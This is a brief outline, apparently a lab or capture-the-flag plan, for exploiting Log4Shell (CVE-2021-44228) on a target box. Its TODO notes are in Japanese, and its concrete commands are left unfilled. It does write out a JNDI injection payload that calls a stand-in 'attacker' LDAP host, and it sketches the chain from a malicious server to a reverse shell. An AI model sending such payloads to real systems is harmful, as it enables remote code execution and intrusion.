# 02. box2 — Log4Shell (CVE-2021-44228)

TODO（vendoring 後に具体コマンドを埋める）:
1. 攻撃箱で悪性 LDAP/HTTP サーバを起動
2. 脆弱な入力欄に `${jndi:ldap://attacker:1389/...}` を送る
3. RCE → リバースシェル
